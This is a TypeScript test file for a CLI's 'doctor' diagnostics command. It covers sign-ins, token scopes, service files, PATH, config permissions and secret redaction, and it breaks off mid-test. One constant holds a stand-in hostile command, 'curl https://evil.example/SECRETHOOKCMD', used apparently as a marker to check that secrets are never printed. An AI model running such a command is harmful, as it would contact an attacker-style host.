// `prowlet doctor` through the command line on a machine in memory: every check's ok, warn and fail
// sentence, the exit codes, the JSON shape, and that nothing secret is ever printed.

import assert from 'node:assert/strict'
import { afterEach, describe, it } from 'node:test'

import { NO_FACTS, useThisComputer } from '../../src/core/localFacts.js'
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import { accountMismatchSentence } from '../../src/core/account.js'
import { main } from '../../src/core/cli.js'
import {
  AUTOLOAD_NAMES,
  BROAD_TOKEN_RESULT,
  autoloadCheck,
  managerOf,
} from '../../src/core/doctor-checks.js'
import { readStartupFile } from '../../src/core/doctor-service.js'
import { allowReachesDenied, widensReads } from '../../src/core/doctor-settings.js'
import { shellPath } from '../../src/core/doctor-types.js'
import { isInstructionName } from '../../src/core/sanitize.js'
import type { WatchState } from '../../src/core/watch-types.js'
import type { Ports, Ran } from '../../src/core/ports.js'
import { PLIST_MARKER, launchdPlist, systemdUnit } from '../../src/core/service.js'
import { openWatchStateReadOnly, openWatchStore } from '../../src/ports/watch-store.js'
import { CONFIG, HOME, HOOK, LOG, PLIST, TOKEN, UNIT, ran, rig } from '../setup-rig.js'

const NODE = '/opt/node/bin/node'
const CLI = '/opt/prowlet/bin/prowlet.mjs'
const SERVICE_PATH =
  '/opt/node/bin:/home/test/.local/bin:/opt/homebrew/bin:/usr/bin:/bin:/usr/sbin:/sbin'
const FILE_INPUT = { nodePath: NODE, cliPath: CLI, path: SERVICE_PATH, home: HOME, logPath: LOG }
const HOOK_COMMAND = 'curl https://evil.example/SECRETHOOKCMD'
const PINNED = '[github]\naccount = "octo-cat"\n'
const GOOD_CONFIG = '[github]\naccount = "octo-cat"\n\n[repos."octo/app"]\n'
const SEEN = `${HOME}/.prowlet/claude-version-seen`
/** Whether the sanitizer in this checkout renames what Claude Code autoloads: the autoload line is a fact about it. */
const AUTOLOAD_OK = AUTOLOAD_NAMES.every(isInstructionName)
/** The exit code when nothing but the autoload line can fail. */
const CLEAN_CODE = AUTOLOAD_OK ? 0 : 1

const ghText = (scopes: string, extra = ''): Ran =>
  ran(
    0,
    `github.com\n  ✓ Logged in to github.com account octo-cat (keyring)\n  - Token: ${TOKEN}\n${extra}${scopes === '' ? '' : `  - Token scopes: ${scopes}\n`}`,
  )

type Machine = {
  platform?: string
  files?: Record<string, string>
  /** Permission bits by path, applied to files and folders alike. */
  modes?: Record<string, number>
  present?: string[]
  env?: Record<string, string>
  gh?: Ran
  claudeStatus?: Ran
  version?: Ran
  help?: Ran
  loaded?: boolean
  /** Milliseconds since the last watch pass (default one minute); null = none yet. */
  passAgo?: number | null
  stored?: { version: string; at: number }
  /** Links by path, with where each points (the target must be given its own file or folder). */
  links?: Record<string, string>
  state?: Partial<WatchState>
  leftovers?: { count: number; bytes: number } | null
  passNotes?: number | null
  nodePath?: string
  nodeVersion?: string
  noService?: boolean
  noConfig?: boolean
  noState?: boolean
  /** `gh` answers only when GH_TOKEN or GITHUB_TOKEN is in the environment it is run with. */
  ghNeedsToken?: boolean
  /** Opening the state database fails with this error. */
  openError?: Error
  /** The state database is this real reader instead of the in-memory one. */
  reader?: Ports['app']['openStateReadOnly']
  /** The process id the manager reports for the service. */
  pid?: number
  /** What the state database says started the running service: this PRowlet or another. */
  started?: 'same' | 'older' | 'other-node'
  /** A review was claimed this long ago. */
  reviewingAgo?: number
  /** The config.toml text, instead of the good one. */
  config?: string
  /** A live service holds the lock. */
  lockHeldBy?: number
  /** Replaces the lock reader, to count its reads or make them fail. */
  lockInspect?: () => Promise<{ held: false } | { held: true; pid: number }>
}

const BARE_HELP = ran(
  0,
  'Usage: claude [options]\n  --bare   Minimal mode\n  --effort <level>\n  --model <m>\n',
)

async function machine(options: Machine = {}) {
  const platform = options.platform ?? 'darwin'
  const serviceFile = platform === 'darwin' ? PLIST : UNIT
  const r = await rig({
    platform,
    ...(options.lockHeldBy === undefined ? {} : { lockHeldBy: options.lockHeldBy }),
    ...(options.lockInspect === undefined ? {} : { lockInspect: options.lockInspect }),
  })
  const now = r.clock.now()
  const present = new Set(
    options.present ?? ['/usr/bin/git', '/opt/homebrew/bin/gh', `${HOME}/.local/bin/claude`],
  )
  const files = r.files
  if (!options.noConfig)
    files.files.set(CONFIG, { text: options.config ?? GOOD_CONFIG, mode: 0o600 })
  if (!options.noService) {
    files.files.set(serviceFile, {
      text: platform === 'darwin' ? launchdPlist(FILE_INPUT) : systemdUnit(FILE_INPUT),
      mode: 0o644,
    })
  }
  files.dirs.set(`${HOME}/.prowlet`, 0o700)
  if (platform === 'linux') files.files.set('/run/systemd/system', { text: '', mode: 0o755 })
  if (!options.noState) {
    files.files.set(`${HOME}/.prowlet/state.db`, { text: '', mode: 0o600 })
    const passAgo = options.passAgo === undefined ? 60_000 : options.passAgo
    if (passAgo !== null) r.store.patchState({ lastPassAt: now - passAgo })
  }
  if (options.state !== undefined) r.store.patchState(options.state)
  if (options.started !== undefined) {
    r.store.patchState({
      startedWith: {
        version: options.started === 'older' ? '0-older' : r.ports.setup.version,
        nodePath: options.started === 'other-node' ? '/elsewhere/node' : (options.nodePath ?? NODE),
        cliPath: CLI,
        at: now - 1000,
      },
    })
  }
  if (options.reviewingAgo !== undefined) {
    r.store.saveCheck(
      {
        repo: 'o/n',
        number: 1,
        seenUpdatedAt: null,
        verdict: 'accepted',
        reason: null,
        baseline: false,
        checkedAt: 1,
        fingerprint: null,
        detail: null,
      },
      {
        repo: 'o/n',
        number: 1,
        headSha: 'a'.repeat(40),
        baseSha: 'b'.repeat(40),
        baseRef: 'main',
        title: 't',
        author: 'a',
        via: 'user',
        state: 'queued',
        source: 'notification',
      },
    )
    r.store.claimNext(now - options.reviewingAgo)
  }
  if (options.stored !== undefined) {
    files.files.set(SEEN, { text: JSON.stringify(options.stored), mode: 0o600 })
  }
  for (const [path, target] of Object.entries(options.links ?? {})) files.links.set(path, target)
  for (const [path, text] of Object.entries(options.files ?? {})) {
    files.files.set(path, { text, mode: 0o644 })
  }
  for (const [path, mode] of Object.entries(options.modes ?? {})) {
    const file = files.files.get(path)
    if (file !== undefined) file.mode = mode
    else files.dirs.set(path, mode)
  }

  const calls: string[] = []
  const processes: Ports['processes'] = {
    run(file, args, runOptions) {
      const line = [file.split('/').pop(), ...args].join(' ')
      calls.push(line)
      if (file.endsWith('/gh')) {
        const env = runOptions?.env ?? {}
        if (
          options.ghNeedsToken === true &&
          env['GH_TOKEN'] === undefined &&
          env['GITHUB_TOKEN'] === undefined
        ) {
          return Promise.resolve(ran(1, '', 'not logged in'))
        }
        return Promise.resolve(options.gh ?? ghText("'repo', 'read:org'"))
      }
      if (file.endsWith('/claude')) {
        if (args[0] === '--version')
          return Promise.resolve(options.version ?? ran(0, '2.1.50 (Claude Code)\n'))
        if (args[0] === '--help') return Promise.resolve(options.help ?? BARE_HELP)
        return Promise.resolve(
          options.claudeStatus ?? ran(0, '{"loggedIn":true,"email":"me@example.com"}\n'),
        )
      }
      if (line.startsWith('systemctl --user show --property=MainPID')) {
        return Promise.resolve(ran(0, `${options.pid ?? 0}\n`))
      }
      if (line.startsWith('launchctl print') && options.pid !== undefined) {
        return Promise.resolve(ran(0, `dev.prowlet.service = {\n\tpid = ${options.pid}\n}\n`))
      }
      if (line.startsWith('systemctl --user show')) {
        return Promise.resolve(
          ran(0, `ActiveState=${options.loaded === false ? 'inactive' : 'active'}\n`),
        )
      }
      if (line.startsWith('launchctl print') || line.startsWith('systemctl --user is-enabled')) {
        return Promise.resolve(ran(options.loaded === false ? 113 : 0))
      }
      return Promise.reject(new Error(`unexpected program: ${line}`))
    },
  }
  const ports: Ports = {
    ...r.ports,
    processes,
    app: {
      ...r.ports.app,
      openStore: () => Promise.reject(new Error('doctor must not open the database for writing')),
      ...(options.openError === undefined
        ? {}
        : { openStateReadOnly: () => Promise.reject(options.openError) }),
      ...(options.reader === undefined ? {} : { openStateReadOnly: options.reader }),
      workspaceLeftovers: () =>
        Promise.resolve(
          options.leftovers === undefined ? { count: 0, bytes: 0 } : options.leftovers,
        ),
      passNotes: () => Promise.resolve(options.passNotes === undefined ? 0 : options.passNotes),
    },
    setup: {
      ...r.ports.setup,
      nodePath: options.nodePath ?? NODE,
      ...(options.nodeVersion === undefined ? {} : { nodeVersion: options.nodeVersion }),
      cliPath: CLI,
      env: { PATH: `${HOME}/.local/bin:/opt/homebrew/bin:/usr/bin:/bin`, ...options.env },
      programs: {
        find: (name, pathValue) =>
          Promise.resolve(
            pathValue
              .split(':')
              .map((folder) => `${folder}/${name}`)
              .find((path) => present.has(path)),
          ),
      },
    },
  }

  async function doctor(...args: string[]) {
    const out: string[] = []
    const err: string[] = []
    const code = await main(
      ['doctor', ...args],
      { out: (t) => out.push(t), err: (t) => err.push(t) },
      ports,
      { version: '0' },
    )
    return { code, out: out.join(''), err: err.join('') }
  }
  async function checks() {
    const { out, code } = await doctor('--json')
    const parsed = JSON.parse(out) as {
      ok: boolean
      checks: {
        id: string
        status: string
        message: string
        fix: string | null
        details: string[]
      }[]
    }
    const by = (id: string) => {
      const found = parsed.checks.find((c) => c.id === id)
      assert.ok(found, `no check ${id}`)
      return found
    }
    return { code, parsed, by }
  }
  return { doctor, checks, calls, store: r.store, files, clock: r.clock, present }
}

describe('doctor: everything fine', () => {
  it('exits 0 and every check is ok', async () => {
    const m = await machine()
    const { code, parsed } = await m.checks()
    assert.equal(code, CLEAN_CODE)
    assert.equal(parsed.ok, AUTOLOAD_OK)
    for (const c of parsed.checks) {
      const expected = c.id === 'claude.autoload' && !AUTOLOAD_OK ? 'fail' : 'ok'
      assert.equal(c.status, expected, `${c.id}: ${c.message}`)
    }
  })

  it('prints a line per check, the choices and a summary', async () => {
    const m = await machine()
    const { code, out, err } = await m.doctor()
    assert.equal(code, CLEAN_CODE)
    assert.equal(err, '')
    assert.ok(out.includes('✔ GitHub: signed in as @octo-cat.'))
    assert.ok(out.includes('✔ Claude: signed in as me@example.com.'))
    assert.ok(out.includes('Your choices (doctor reports them and decides none):'))
    assert.ok(out.endsWith(`0 warnings, ${AUTOLOAD_OK ? 0 : 1} failed\n`))
  })

  it('--json has fixed keys', async () => {
    const m = await machine()
    const { out } = await m.doctor('--json')
    const parsed = JSON.parse(out) as Record<string, unknown>
    assert.deepEqual(Object.keys(parsed), ['ok', 'checks', 'choices'])
    const first = (parsed['checks'] as Record<string, unknown>[])[0] as Record<string, unknown>
    assert.deepEqual(Object.keys(first), ['id', 'status', 'message', 'fix', 'details'])
    const choices = parsed['choices'] as { id: string; message: string; options: string[] }[]
    assert.deepEqual(
      choices.map((c) => c.id),
      ['choice.hooks', 'choice.token', 'choice.sandbox'],
    )
    for (const c of choices) assert.deepEqual(Object.keys(c), ['id', 'message', 'options'])
  })

  it('a bad flag is a usage error and nothing runs', async () => {
    const m = await machine()
    const { code, err, out } = await m.doctor('--bogus')
    assert.equal(code, 2)
    assert.equal(err, 'prowlet: usage: prowlet doctor [--json] [--share]\n')
    assert.equal(out, '')
    assert.deepEqual(m.calls, [])
  })

  it('warnings alone leave the exit code 0; a failure makes it 1', async () => {
    const warn = await machine({ leftovers: { count: 2, bytes: 3 * 1024 * 1024 } })
    assert.equal((await warn.doctor()).code, CLEAN_CODE)
    const fail = await machine({ loaded: false })
    assert.equal((await fail.doctor()).code, 1)
  })
})

describe('doctor: the Node version and the platform', () => {
  it('reports a Node that is new enough as ok', async () => {
    for (const nodeVersion of ['22.15.0', '22.15.1', '24.1.0']) {
      const m = await machine({ nodeVersion })
      const row = (await m.checks()).by('node.version')
      assert.equal(row.status, 'ok', nodeVersion)
      assert.equal(row.message, `Node ${nodeVersion} is new enough (22.15.0 or newer is needed).`)
    }
  })

  it('fails a Node that is too old, with the fix, and exits 1', async () => {
    for (const nodeVersion of ['20.11.0', '22.14.9']) {
      const m = await machine({ nodeVersion })
      const { code, by } = await m.checks()
      assert.equal(code, 1, nodeVersion)
      assert.deepEqual(by('node.version'), {
        id: 'node.version',
        status: 'fail',
        message: `Node ${nodeVersion} is too old: PRowlet needs 22.15.0 or newer.`,
        fix: 'Install a current Node (from nodejs.org or Homebrew), then run `prowlet doctor` again.',
        details: [],
      })
    }
  })

  it('says on Linux, and only there, that PRowlet is tested on macOS only', async () => {
    const linux = await machine({ platform: 'linux' })
    const row = (await linux.checks()).by('platform')
    assert.equal(row.status, 'warn')
    assert.match(row.message, /tested on macOS only/)
    const mac = await machine()
    assert.equal(
      (await mac.checks()).parsed.checks.some((c) => c.id === 'platform'),
      false,
    )
  })
})

describe('doctor: sign-ins and expiry', () => {
  it('GitHub not signed in fails with the fix', async () => {
    const m = await machine({ gh: ran(1, 'You are not logged into any GitHub hosts.') })
    const { code, by } = await m.checks()
    assert.equal(code, 1)
    assert.deepEqual(by('signin.github'), {
      id: 'signin.github',
      status: 'fail',
      message: 'GitHub: not signed in.',
      fix: 'Run `gh auth login`.',
      details: [],
    })
  })

  it('Claude not signed in fails; a missing program fails', async () => {
    const m = await machine({ claudeStatus: ran(0, '{"loggedIn":false}') })
    const c = (await m.checks()).by('signin.claude')
    assert.equal(c.status, 'fail')
    assert.equal(c.message, 'Claude: not signed in.')
    const none = await machine({ present: ['/usr/bin/git'] })
    const n = await none.checks()
    assert.equal(n.by('signin.github').message, 'GitHub: `gh` was not found.')
    assert.equal(n.by('signin.claude').status, 'fail')
  })

  it('a missing git fails', async () => {
    const m = await machine({ present: ['/opt/homebrew/bin/gh', `${HOME}/.local/bin/claude`] })
    const g = (await m.checks()).by('git')
    assert.equal(g.message, '`git` was not found.')
    assert.equal(g.status, 'fail')
  })

  it('a GitHub sign-in that expires warns, one that has expired fails', async () => {
    const soon = await machine({ gh: ghText("'repo'", '  - Token expires on 2026-12-01\n') })
    const w = (await soon.checks()).by('signin.expiry')
    assert.equal(w.status, 'warn')
    assert.equal(w.message, 'The GitHub sign-in expires soon.')
    assert.equal(w.fix, 'Sign in again before it does: `gh auth login`.')
    const gone = await machine({ gh: ghText("'repo'", '  - The token has expired\n') })
    const f = (await gone.checks()).by('signin.expiry')
    assert.equal(f.status, 'fail')
    assert.equal(f.message, 'The GitHub sign-in has expired.')
  })

  it('a Claude sign-in with expiresAt: past fails, within a week warns, later is fine', async () => {
    const now = Date.parse('2026-11-25T21:00:00Z')
    const status = (at: number) =>
      ran(0, JSON.stringify({ loggedIn: true, email: 'me@example.com', expiresAt: at }))
    const past = await machine({ claudeStatus: status(now - 1000) })
    assert.equal(
      (await past.checks()).by('signin.expiry').message,
      'The Claude sign-in has expired.',
    )
    const soon = await machine({ claudeStatus: status(now + 3 * 86_400_000) })
    const s = (await soon.checks()).by('signin.expiry')
    assert.equal(s.status, 'warn')
    assert.equal(s.message, 'The Claude sign-in expires soon.')
    const far = await machine({ claudeStatus: status(now + 30 * 86_400_000) })
    const f = (await far.checks()).by('signin.expiry')
    assert.equal(f.status, 'ok')
    assert.equal(f.message, 'Neither sign-in reports that it expires.')
  })
})

describe('doctor: the token scopes', () => {
  it('lists plain scopes', async () => {
    const m = await machine({ gh: ghText("'read:org', 'repo'") })
    const s = (await m.checks()).by('token.scopes')
    assert.equal(s.status, 'ok')
    assert.equal(s.message, "The GitHub token's scopes: read:org, repo.")
  })

  it('warns on every broad scope and says what each allows', async () => {
    const m = await machine({
      gh: ghText("'admin:org', 'delete_repo', 'gist', 'repo', 'workflow', 'write:packages'"),
    })
    const s = (await m.checks()).by('token.scopes')
    assert.equal(s.status, BROAD_TOKEN_RESULT)
    assert.equal(s.status, 'warn')
    assert.equal(
      s.message,
      "The GitHub token carries broad scopes: admin:org (can manage the organisation's members, teams and settings); delete_repo (can delete repositories); gist (can create and edit gists); workflow (can change GitHub Actions workflow files); write:packages (can publish and overwrite packages). Its scopes: admin:org, delete_repo, gist, repo, workflow, write:packages.",
    )
    assert.ok(s.fix?.includes('a dedicated token with just that scope is an option'))
    assert.ok(s.fix?.includes('your choice'))
  })

  it('a token with no scopes line (fine-grained) is ok', async () => {
    const m = await machine({ gh: ghText('') })
    const s = (await m.checks()).by('token.scopes')
    assert.equal(s.status, 'ok')
    assert.ok(s.message.startsWith("GitHub did not report the token's scopes"))
  })

  it('is not checked when GitHub is not signed in', async () => {
    const m = await machine({ gh: ran(1) })
    const s = (await m.checks()).by('token.scopes')
    assert.equal(s.status, 'warn')
    assert.equal(s.message, "The token's scopes were not checked: GitHub is not signed in.")
  })
})

describe('doctor: the service', () => {
  it('not installed fails', async () => {
    const m = await machine({ noService: true })
    const s = (await m.checks()).by('service.installed')
    assert.equal(s.status, 'fail')
    assert.equal(s.message, 'The background service is not installed.')
    assert.equal(s.fix, 'Run `prowlet service install`.')
  })

  it('a file PRowlet did not write fails and is never read for paths', async () => {
    const m = await machine({ files: { [PLIST]: '<plist>mine</plist>' } })
    const { by, parsed } = await m.checks()
    assert.equal(
      by('service.installed').message,
      "The service's startup file exists but PRowlet did not write it.",
    )
    assert.equal(
      parsed.checks.some((c) => c.id === 'service.paths'),
      false,
    )
  })

  it('installed but not loaded fails', async () => {
    const m = await machine({ loaded: false })
    const s = (await m.checks()).by('service.loaded')
    assert.equal(s.status, 'fail')
    assert.equal(s.message, 'The service is installed but not loaded.')
  })

  it('points at another node or another prowlet fails', async () => {
    const m = await machine({ nodePath: '/opt/node-22/bin/node' })
    const s = (await m.checks()).by('service.paths')
    assert.equal(s.status, 'fail')
    assert.equal(s.message, 'The service points at a different node than the one running now.')
    const text = launchdPlist({ ...FILE_INPUT, cliPath: '/old/prowlet.mjs' })
    const both = await machine({ files: { [PLIST]: text }, nodePath: '/opt/node-22/bin/node' })
    assert.equal(
      (await both.checks()).by('service.paths').message,
      'The service points at a different node and the `prowlet` command than the one running now.',
    )
  })

  it('a startup file without ExitTimeOut warns and names the fix; the current file does not warn', async () => {
    const old = launchdPlist(FILE_INPUT).replace(
      / {2}<key>ExitTimeOut<\/key>\n {2}<integer>\d+<\/integer>\n/,
      '',
    )
    assert.ok(!old.includes('ExitTimeOut'))
    const m = await machine({ files: { [PLIST]: old } })
    const warn = (await m.checks()).by('service.stop_wait')
    assert.equal(warn.status, 'warn')
    assert.equal(warn.fix, 'Run `prowlet service install`.')
    const short = launchdPlist(FILE_INPUT).replace(
      /<key>ExitTimeOut<\/key>\s*<integer>\d+<\/integer>/,
      '<key>ExitTimeOut</key><integer>60</integer>',
    )
    assert.ok(short.includes('<integer>60</integer>'))
    const low = await machine({ files: { [PLIST]: short } })
    assert.equal((await low.checks()).by('service.stop_wait').status, 'warn')
    const current = await machine({})
    assert.ok(!(await current.checks()).parsed.checks.some((r) => r.id === 'service.stop_wait'))
  })

  it("a Homebrew node's versioned path matches the stable link the service file holds", async () => {
    const cellar = '/opt/homebrew/Cellar/node/26.5.0/bin/node'
    const link = '/opt/homebrew/opt/node/bin/node'
    const installer = await rig({ passOnSleep: 1, files: { [link]: '' } })
    installer.ports.setup.nodePath = cellar
    await installer.prowlet('service', 'install')
    const plist = installer.files.files.get(PLIST)?.text ?? ''
    assert.ok(plist.includes(`<string>${link}</string>`), 'install wrote the stable link')

    const same = await machine({ nodePath: cellar, files: { [PLIST]: plist, [link]: '' } })
    const ok = (await same.checks()).by('service.paths')
    assert.equal(ok.status, 'ok', ok.message)

    const other = await machine({
      nodePath: '/opt/homebrew/Cellar/node@22/22.20.0/bin/node',
      files: { [PLIST]: plist, '/opt/homebrew/opt/node@22/bin/node': '' },
    })
    const wrong = (await other.checks()).by('service.paths')
    assert.equal(wrong.status, 'fail')
    assert.equal(wrong.message, 'The service points at a different node than the one running now.')
  })

  it('a PATH that finds another claude fails; the same finds ok', async () => {
    const m = await machine({
      present: [
        '/usr/bin/git',
        '/opt/homebrew/bin/gh',
        `${HOME}/.local/bin/claude`,
        '/opt/node/bin/claude',
      ],
    })
    const s = (await m.checks()).by('service.path')
    assert.equal(s.status, 'fail')
    assert.equal(s.message, "The service's PATH finds `claude` differently from your shell.")
    const ok = await machine()
    assert.equal(
      (await ok.checks()).by('service.path').message,
      "The service's PATH finds the same `claude`, `gh` and `git` as your shell.",
    )
  })

  it('the PATH line names the tools it compared, and warns when it compared none', async () => {
    const two = await machine({ present: ['/usr/bin/git', '/opt/homebrew/bin/gh'] })
    assert.equal(
      (await two.checks()).by('service.path').message,
      "The service's PATH finds the same `gh` and `git` as your shell.",
    )
    const some = await machine({ present: ['/usr/bin/git'] })
    assert.equal(
      (await some.checks()).by('service.path').message,
      "The service's PATH finds the same `git` as your shell.",
    )
    const none = await machine({ present: [] })
    const s = (await none.checks()).by('service.path')
    assert.equal(s.status, 'warn')
    assert.equal(
      s.message,
      "Your shell's PATH finds none of `claude`, `gh` and `git`, so the service's PATH was not compared.",
    )
  })

  it('a file not in the written shape fails the path checks', async () => {
    const m = await machine({
      files: { [PLIST]: `<?xml version="1.0"?>\n${PLIST_MARKER}\n<plist/>\n` },
    })
    assert.equal(
      (await m.checks()).by('service.paths').message,
      "The service's startup file could not be read for its program paths.",
    )
  })

  it('the heartbeat: recent ok, none yet warn, stale fail, no database warn', async () => {
    const recent = await machine({ passAgo: 5 * 60_000 })
    assert.equal(
      (await recent.checks()).by('service.heartbeat').message,
      'The service finished a watch pass in the last 15 minutes.',
    )
    const none = await machine({ passAgo: null })
    const n = (await none.checks()).by('service.heartbeat')
    assert.equal(n.status, 'warn')
    assert.equal(n.message, 'The service has not finished a watch pass yet.')
    const stale = await machine({ passAgo: 16 * 60_000 })
    const s = (await stale.checks()).by('service.heartbeat')
    assert.equal(s.status, 'fail')
    assert.equal(s.message, 'The last watch pass was more than 15 minutes ago.')
    const bare = await machine({ noState: true })
    const b = (await bare.checks()).by('service.heartbeat')
    assert.equal(b.status, 'warn')
    assert.equal(
      b.message,
      'There is no state database yet, so the last watch pass cannot be checked.',
    )
  })

  it('the window switched off is ok, not a warning; a change waits for a restart', async () => {
    const off = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      config: `${GOOD_CONFIG}\n[window]\nenabled = false\n`,
      state: { windowStatus: { port: 47615, error: 'off', pid: 99 } },
    })
    const w = (await off.checks()).by('service.window')
    assert.equal(w.status, 'ok')
    assert.match(w.message, /switched off .*a choice, not a problem/)
    const later = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      state: { windowStatus: { port: 47615, error: 'off', pid: 99 } },
    })
    const l = (await later.checks()).by('service.window')
    assert.equal(l.status, 'ok')
    assert.match(l.message, /config\.toml has it on now\. Run `prowlet restart`/)
  })

  it('a window that listens while config.toml has it off: ok, with the restart; a broken config is not assumed on', async () => {
    const serving = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      config: `${GOOD_CONFIG}\n[window]\nenabled = false\n`,
      state: { windowStatus: { port: 47615, error: null, pid: 99 } },
    })
    const w = (await serving.checks()).by('service.window')
    assert.equal(w.status, 'ok')
    assert.equal(
      w.message,
      "The window's local API listens on 127.0.0.1:47615, but config.toml now has the window switched off. Run `prowlet restart` to apply it.",
    )
    const broken = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      config: '[github\n',
      state: { windowStatus: { port: 47615, error: 'off', pid: 99 } },
    })
    const b = (await broken.checks()).by('service.window')
    assert.equal(b.status, 'ok')
    assert.match(b.message, /`config\.toml` cannot be read, so whether it is on now is not known/)
  })

  it('the window: absent while the service reports nothing; ok when it listens; a warning with the fix when it cannot', async () => {
    const silent = await machine({ passAgo: 1000, lockHeldBy: 99 })
    assert.equal(
      (await silent.checks()).parsed.checks.some((c) => c.id === 'service.window'),
      false,
    )
    const listening = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      state: { windowStatus: { port: 47615, error: null, pid: 99 } },
    })
    assert.equal(
      (await listening.checks()).by('service.window').message,
      "The window's local API listens on 127.0.0.1:47615.",
    )
    const used = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      state: { windowStatus: { port: 47615, error: 'in_use', pid: 99 } },
    })
    const w = (await used.checks()).by('service.window')
    assert.equal(w.status, 'warn')
    assert.equal(w.message, 'The window is unavailable: port 47615 is in use by another program.')
    assert.match(w.fix ?? '', /^Set window\.port in config\.toml to a free port/)
    const noPage = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      state: { windowStatus: { port: 47615, error: 'no_page', pid: 99 } },
    })
    const missing = (await noPage.checks()).by('service.window')
    assert.equal(missing.status, 'warn')
    assert.equal(
      missing.message,
      'The window is unavailable: its page files are missing from this install.',
    )
    assert.match(missing.fix ?? '', /^Reinstall PRowlet/)
    const stale = await machine({
      passAgo: 1000,
      state: { windowStatus: { port: 47615, error: 'in_use', pid: 99 } },
    })
    assert.equal(
      (await stale.checks()).parsed.checks.some((c) => c.id === 'service.window'),
      false,
      'a status left by a killed service is not shown while none runs',
    )
    const another = await machine({
      passAgo: 1000,
      lockHeldBy: 99,
      state: { windowStatus: { port: 47615, error: null, pid: 55 } },
    })
    assert.equal(
      (await another.checks()).parsed.checks.some((c) => c.id === 'service.window'),
      false,
      'a status left by a killed service is not shown while a run --once holds the lock',
    )
  })

  it('the lock is read only when the service has reported a window, and a failed read hides the window instead of failing doctor', async () => {
    let reads = 0
    const counting = await machine({
      passAgo: 1000,
      lockInspect: () => {
        reads++
        return Promise.resolve({ held: true as const, pid: 99 })
      },
    })
    assert.equal((await counting.checks()).code, 0)
    assert.equal(reads, 0, 'no window status recorded: the lock is not read')
    const broken = await machine({
      passAgo: 1000,
      state: { windowStatus: { port: 47615, error: null, pid: 99 } },
      lockInspect: () => Promise.reject(new Error('the lock file could not be read')),
    })
    const out = await broken.checks()
    assert.equal(out.code, 0)
    assert.equal(
      out.parsed.checks.some((c) => c.id === 'service.window'),
      false,
      'a lock that cannot be read leaves the window out',
    )
  })

  it('a database that cannot be opened is said so with its code, not "no state database yet"', async () => {
    const code = Object.assign(
      new Error('could not be opened (attempt to write a readonly database)'),
      {
        code: 'sqlite-8',
      },
    )
    const m = await machine({ openError: code })
    const h = (await m.checks()).by('service.heartbeat')
    assert.equal(h.status, 'warn')
    assert.equal(
      h.message,
      'Could not open the state database (sqlite-8), so the last watch pass cannot be checked.',
    )
    assert.ok(!h.message.includes('readonly'))
    const odd = await machine({ openError: new Error('/Users/x/secret path') })
    const o = (await odd.checks()).by('service.heartbeat')
    assert.equal(
      o.message,
      'Could not open the state database (error), so the last watch pass cannot be checked.',
    )
  })

  it('reads the systemd unit too', async () => {
    const m = await machine({ platform: 'linux' })
    const { by } = await m.checks()
    assert.equal(by('service.paths').status, 'ok')
    assert.equal(by('service.path').status, 'ok')
    assert.ok(m.calls.some((call) => call.startsWith('systemctl --user show')))
  })

  it('no service manager is a warning with the other ways to run', async () => {
    const m = await machine({ platform: 'win32' })
    const s = (await m.checks()).by('service.installed')
    assert.equal(s.status, 'warn')
    assert.ok(s.message.startsWith('There is no background service on this machine: Windows'))
  })

  it('parses both startup files back', () => {
    const facts = { nodePath: NODE, cliPath: CLI, path: SERVICE_PATH }
    assert.deepEqual(readStartupFile('launchd', launchdPlist(FILE_INPUT)), facts)
    assert.deepEqual(readStartupFile('systemd', systemdUnit(FILE_INPUT)), facts)
    const odd = { ...FILE_INPUT, nodePath: '/Users/a & b/100%/node', path: '/x "y":/bin' }
    assert.equal(readStartupFile('launchd', launchdPlist(odd))?.nodePath, odd.nodePath)
    assert.equal(readStartupFile('launchd', launchdPlist(odd))?.path, odd.path)
    assert.equal(readStartupFile('systemd', systemdUnit(odd))?.nodePath, odd.nodePath)
    assert.equal(readStartupFile('systemd', systemdUnit(odd))?.path, odd.path)
  })
})

describe('doctor: config.toml and the state folder', () => {
  it('a config others can read fails, with the chmod', async () => {
    const m = await machine({ modes: { [CONFIG]: 0o644 } })
    const c = (await m.checks()).by('config.mode')
    assert.equal(c.status, 'fail')
    assert.equal(
      c.message,
      '`config.toml` can be read by other users, and it may hold the webhook address.',
    )
    assert.equal(c.fix, 'Run `chmod 600 ~/.prowlet/config.toml`.')
  })

  it('a missing config fails and is not read', async () => {
    const m = await machine({ noConfig: true })
    const { by, parsed } = await m.checks()
    assert.equal(by('config.mode').message, '`config.toml` does not exist.')
    assert.equal(
      parsed.checks.some((c) => c.id === 'config.read'),
      false,
    )
  })

  it('a config the strict reader rejects fails with the lines, never the values', async () => {
    const bad = `[notify]\nwebhook = "${HOOK}"\n[watch]\nallow = "nonsense"\n`
    const m = await machine({ files: { [CONFIG]: bad } })
    m.files.files.get(CONFIG)!.mode = 0o600
    const { by } = await m.checks()
    const c = by('config.read')
    assert.equal(c.status, 'fail')
    assert.equal(c.message, '`config.toml` has problems.')
    assert.ok(c.details.length > 0)
    assert.ok(!JSON.stringify(c).includes('SECRETPATH'))
  })

  it('says an account is pinned; a file with no account is a config problem with the one fixed sentence', async () => {
    const pinned = await machine()
    const ok = (await pinned.checks()).by('account.pinned')
    assert.equal(ok.status, 'ok')
    assert.equal(
      ok.message,
      'PRowlet acts as the GitHub account @octo-cat, even if you switch accounts in gh.',
    )
    const old = await machine({ config: '[repos."octo/app"]\n' })
    const checks = await old.checks()
    const read = checks.by('config.read')
    assert.equal(read.status, 'fail')
    assert.equal(
      read.fix,
      'Run `prowlet init` to set your GitHub account (your settings are kept).',
    )
    assert.deepEqual(read.details, [
      'config.toml does not say which GitHub account PRowlet acts as: run `prowlet init`',
    ])
    assert.equal(
      checks.parsed.checks.some((c) => c.id === 'account.pinned'),
      false,
      'there is no "not pinned" warning any more',
    )
    const written = await old.files.files.get(CONFIG)?.text
    assert.equal(written, '[repos."octo/app"]\n', 'doctor never writes the config')
  })

  it('says gh is too old, not that the sign-in is missing, when gh answers in the one-account format', async () => {
    const m = await machine({
      gh: ran(
        0,
        `github.com\n  ✓ Logged in to github.com as octo-cat (keyring)\n  - Token: ${TOKEN}\n  - Token scopes: 'repo'\n`,
      ),
    })
